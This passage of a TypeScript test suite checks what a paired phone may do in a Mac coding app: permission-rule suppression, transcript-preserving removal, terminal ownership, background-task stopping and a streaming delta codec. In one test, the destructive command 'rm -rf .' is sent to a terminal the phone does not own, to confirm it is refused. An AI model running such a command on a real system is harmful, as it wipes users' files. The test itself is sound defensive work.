    fs.writeFileSync(path.join(h.home, '.claude', '.fake-permission-flags'), 'suppress');
    await api.conversations.send(f.convId, 'Create the output file');
    const req = await waitFor(() => lastState(f.convId)?.pendingPermissions[0], 'the suppressed request');
    expect(req.suppressAlwaysAllowRule).toBe(true);
    expect(req.suggestions).toBeUndefined();

    // The guard lets the session-scoped setMode through without `rules` (it cannot see the request); the handler refuses it.
    const setMode = { type: 'setMode', mode: 'acceptEdits', destination: 'session' };
    const free = await refuse('conversations:respondPermission', [f.convId, req.requestId, { behavior: 'allow', updatedPermissions: [setMode] }]);
    expect([free.code, free.message]).toEqual(['HANDLER_ERROR', ALWAYS_ALLOW_SUPPRESSED_MESSAGE]);
    arm('rules');
    const rule = { type: 'addRules', rules: [{ toolName: 'Write' }], behavior: 'allow', destination: 'localSettings' };
    const armed = await refuse('conversations:respondPermission', [f.convId, req.requestId, { behavior: 'allow', updatedPermissions: [rule] }]);
    expect([armed.code, armed.message]).toEqual(['HANDLER_ERROR', ALWAYS_ALLOW_SUPPRESSED_MESSAGE]);
    expect(lastState(f.convId)!.pendingPermissions.map((p) => p.requestId)).toEqual([req.requestId]);

    await viaPhone('conversations:respondPermission', [f.convId, req.requestId, { behavior: 'allow' }]);
    await waitFor(() => lastState(f.convId)?.phase === 'idle' && lastState(f.convId)!.pendingPermissions.length === 0, 'the allowed turn');
  });

  it('pageLimit: the history calls insist on their anchor and clamp the page for a phone', async () => {
    await seed();
    expect((await refuse('conversations:loadEarlier', [f.convId])).code).toBe('BAD_ARGS');
    // The clamp itself is unit-tested (packages/protocol/tests/guards.test.ts); here it must not change what a small page returns.
    expect(await viaPhone('conversations:open', [f.convId, { limit: 10_000 }])).toEqual(jsonSafe(await api.conversations.open(f.convId)));
  });

  it('removeOptions: the phone\'s remove still only drops the record, and cannot ask for a deletion', async () => {
    await seed();
    arm('write');
    const conv = await api.conversations.create(f.projectId, { accountId: f.personalId });
    await api.conversations.send(conv.id, 'Remember the codeword PAPAYA-42');
    await waitFor(() => lastState(conv.id)?.phase === 'idle', 'the seeded turn');
    const transcript = s.store.latestSegment(conv.id)!.transcriptPath;

    const worktree = { expected: { changedFiles: [], ignoredFiles: [], ignoredTruncated: false } };
    for (const opts of [{ transcripts: true }, { worktree }, {}]) {
      const denied = await refuse('conversations:remove', [conv.id, opts]);
      expect([JSON.stringify(opts), denied.code]).toEqual([JSON.stringify(opts), 'REMOTE_DENIED']);
      expect(denied.message).toMatch(/only be done on your Mac/);
    }
    expect(s.store.getConversation(conv.id)).toBeTruthy();
    expect(fs.existsSync(transcript)).toBe(true);

    // The removal a paired phone has always had: the record goes, the transcript stays exactly where it was.
    await viaPhone('conversations:remove', [conv.id]);
    expect(s.store.getConversation(conv.id)).toBeUndefined();
    expect(fs.existsSync(transcript)).toBe(true);
    // Reading what a full removal would destroy is free; it deletes nothing.
    const preview = await viaPhone('conversations:previewRemove', [f.convId]) as { transcripts: { path: string }[] };
    expect(preview.transcripts.length).toBeGreaterThan(0);
    expect(fs.existsSync(preview.transcripts[0]!.path)).toBe(true);
  });

  it('terminalOwned: the phone may drive its own terminal, never a window\'s', async () => {
    await seed();
    arm('shell');
    const { terminalId } = await viaPhone('terminal:open', [f.convId, { cols: 80, rows: 24, kind: 'shell' }]) as { terminalId: string };
    remoteTerminals.add(terminalId);
    await viaPhone('terminal:write', [terminalId, 'echo muxcode-phone-ok\n']);
    await waitFor(() => events.some((e) => e.type === 'terminal.data' && e.terminalId === terminalId && e.data.includes('muxcode-phone-ok')), 'the phone shell output');

    for (const ch of ['terminal:write', 'terminal:resize', 'terminal:close'] as const) {
      const args = ch === 'terminal:write' ? [f.windowTerminalId, 'rm -rf .\n'] : ch === 'terminal:resize' ? [f.windowTerminalId, 10, 10] : [f.windowTerminalId];
      const refusal = await refuse(ch, args);
      expect([ch, refusal.code]).toEqual([ch, 'NOT_OWNER']);
    }
    expect((await refuse('terminal:write', [''])).code).toBe('BAD_ARGS');
  });
});

describe('remote dispatch: the device is its own owner', () => {
  it('holds its own git watch refs and terminals, and releaseOwner cleans them up', async () => {
    await seed();
    const owner = remoteOwner(DEVICE);
    expect(owner).toBe('remote:phone-1');
    expect(s.handlersFor(owner)).not.toBe(api);

    const watched: string[] = [];
    const unwatched: string[] = [];
    const git = s.git as unknown as { watch(c: string): void; unwatch(c: string): void };
    const realWatch = git.watch.bind(git);
    const realUnwatch = git.unwatch.bind(git);
    git.watch = (c) => {
      watched.push(c);
      realWatch(c);
    };
    git.unwatch = (c) => {
      unwatched.push(c);
      realUnwatch(c);
    };

    await viaPhone('git:watch', [f.projectPath]);
    await viaPhone('git:watch', [f.projectPath]);
    await api.git.watch(f.projectPath);
    arm('shell');
    const { terminalId } = await viaPhone('terminal:open', [f.convId, { cols: 80, rows: 24, kind: 'shell' }]) as { terminalId: string };
    expect(watched).toHaveLength(3);

    await s.releaseOwner(owner);
    expect(unwatched).toEqual([f.projectPath, f.projectPath]);                  // the window's ref is untouched
    await waitFor(() => events.some((e) => e.type === 'terminal.exit' && e.terminalId === terminalId), 'the phone terminal closing');
    expect(events.some((e) => e.type === 'terminal.exit' && e.terminalId === f.windowTerminalId)).toBe(false);
  });

  it('carries the contract itself: the phone calls the typed MuxApi and the frames really cross', async () => {
    await seed();
    const projects = await loop.mux.projects.list();
    expect(projects.map((p) => p.name)).toContain('harbor');
    const info = await loop.mux.app.getInfo();
    expect(info.name).toBe('MuxCode');
    await expect(loop.mux.git.status('/')).rejects.toThrow(/Not a MuxCode project/);   // the handler's own guard, verbatim

    expect(loop.sent.map((frame) => (frame.t === 'req' ? frame.ch : frame.t))).toEqual(['projects:list', 'app:getInfo', 'git:status']);
    expect(loop.sent.map((frame) => (frame.t === 'req' ? frame.id : -1))).toEqual([1, 2, 3]);
    expect(loop.received.map((frame) => (frame.t === 'res' ? frame.ok : true))).toEqual([true, true, false]);
    expect(loop.inflight()).toBe(0);
  });
});

describe('remote dispatch: stopping background work from a phone', () => {
  // The phone's wall Stop, its monitor's and Stop all (apps/mobile/src/agents/stop.ts) are `conversations:stopBackgroundTask`, `allow`
  // at no capability. Through the phone it is the Mac's own stop: one `stop_task` control request for the one task (TF 5.8), and the
  // task ends through the background stream the wall reads, the rest left running.
  it("a phone's stopBackgroundTask reaches the CLI as stop_task, and only that task ends", async () => {
    await seed();
    // The fake CLI's `agents` scenario: one background sub-agent and one workflow, still running after the turn, settled by stop_task.
    fs.writeFileSync(path.join(h.home, '.claude', '.fake-scenario'), 'agents');
    await viaPhone('conversations:send', [f.convId, 'Run the checks']);
    const running = await waitFor(() => {
      const tasks = lastBackground(f.convId);
      return tasks && tasks.filter((t) => t.status === 'running').length === 2 ? tasks : undefined;
    }, 'two background tasks running');
    const agent = running.find((t) => t.kind === 'agent')!;
    const workflow = running.find((t) => t.kind === 'workflow')!;
    expect(agent).toMatchObject({ source: 'live', background: true });

    // The phone reads the list the window reads, and with every capability off it may stop one of them.
    const listed = (await viaPhone('conversations:backgroundTasks', [f.convId])) as BackgroundTask[];
    expect(listed.find((t) => t.id === agent.id)?.status).toBe('running');
    const asked = vi.spyOn(ClaudeProcess.prototype, 'request');
    await expect(viaPhone('conversations:stopBackgroundTask', [f.convId, agent.id])).resolves.toBeUndefined();
    expect(asked.mock.calls.filter((c) => c[0] === 'stop_task').map((c) => c[1])).toEqual([{ task_id: agent.id }]);

    await waitFor(() => lastBackground(f.convId)?.find((t) => t.id === agent.id)?.status === 'stopped', 'the agent stopped on the stream');
    const after = (await viaPhone('conversations:backgroundTasks', [f.convId])) as BackgroundTask[];
    // MuxCode's own stop gives no reason: the phone's tile reads plain "Stopped" (TF 5.8).
    expect(after.find((t) => t.id === agent.id)).toMatchObject({ status: 'stopped' });
    expect(after.find((t) => t.id === agent.id)?.stopReason).toBeUndefined();
    expect(after.find((t) => t.id === workflow.id)?.status).toBe('running');

    // Stop all's second call: the workflow, then nothing runs.
    await viaPhone('conversations:stopBackgroundTask', [f.convId, workflow.id]);
    await waitFor(() => lastBackground(f.convId)?.every((t) => t.status !== 'running'), 'no task running');
    expect(asked.mock.calls.filter((c) => c[0] === 'stop_task').map((c) => c[1])).toEqual([{ task_id: agent.id }, { task_id: workflow.id }]);

    // With no live process the Mac refuses, and the phone gets the Mac's own sentence (the one the phone words as "no longer running").
    await api.conversations.stop(f.convId);
    const refused = await refuse('conversations:stopBackgroundTask', [f.convId, workflow.id]);
    expect(refused.code).toBe('HANDLER_ERROR');
    expect(refused.message).toBe('Only a running chat session can stop a background task');
  }, 60_000);
});

describe('remote dispatch: a real turn over the delta codec', () => {
  it('re-expands a streaming turn byte-identically, and rewrites rather than appends when the text is not extended', async () => {
    await seed();
    const encoder = new DeltaEncoder();
    const expander = new DeltaExpander();
    // The fake CLI's `slow` scenario streams its reply word by word (tests/fixtures/fake-claude.mjs), which is what a real turn looks
    // like to the encoder. The default `ok` reply arrives inside one flush window and would only ever produce `put` deltas.
    fs.writeFileSync(path.join(h.home, '.claude', '.fake-scenario'), 'slow');
    const from = events.length;

    await viaPhone('conversations:send', [f.convId, 'Summarise the layout pass in a couple of sentences']);
    await waitFor(() => lastState(f.convId)?.phase === 'idle'
      && events.some((e) => e.type === 'session.items' && e.conversationId === f.convId && e.items.some((i) => i.kind === 'turn_result')), "the phone's turn");

    const stream = events.slice(from).filter((e): e is SessionItemsEvent => e.type === 'session.items' && e.conversationId === f.convId);
    expect(stream.length).toBeGreaterThan(3);

    let appended = 0;
    let lastText: Extract<SessionItemsEvent['items'][number], { kind: 'assistant_text' }> | undefined;
    for (const event of stream) {
      const body = encoder.encode(event);
      appended += body.deltas.filter((d) => d.op === 'append').length;
      // Through the wire, as an `items` frame: a lenient decode must not change a single byte of what the expander rebuilds.
      const frame = decodeHostFrame(encodeFrame({ t: 'items', seq: 1, ...body }));
      expect(frame?.t).toBe('items');
      const { seq: _seq, t: _t, ...received } = frame as Extract<typeof frame, { t: 'items' }>;
      const expanded = expander.expand(received as ItemsBody);
      expect(expanded.resync).toBeUndefined();
      expect(JSON.stringify(expanded.event)).toBe(JSON.stringify(event));
      for (const item of event.items) if (item.kind === 'assistant_text') lastText = item;
    }
    // The fake CLI streams word by word (tests/fixtures/fake-claude.mjs), so a real turn really does compress to appends.
    expect(appended).toBeGreaterThan(0);

    // A rewrite, not an extension: `transcript/reducer.ts` does this whenever a committed frame replaces streamed text.
    expect(lastText).toBeDefined();
    const rewritten: SessionItemsEvent = {
      type: 'session.items', conversationId: f.convId, items: [{ ...lastText!, text: 'A different answer entirely.' }],
    };
    const body = encoder.encode(rewritten);
    expect(body.deltas.map((d) => d.op)).toEqual(['put']);
    expect(JSON.stringify(expander.expand(body).event)).toBe(JSON.stringify(rewritten));
  }, 60_000);
});
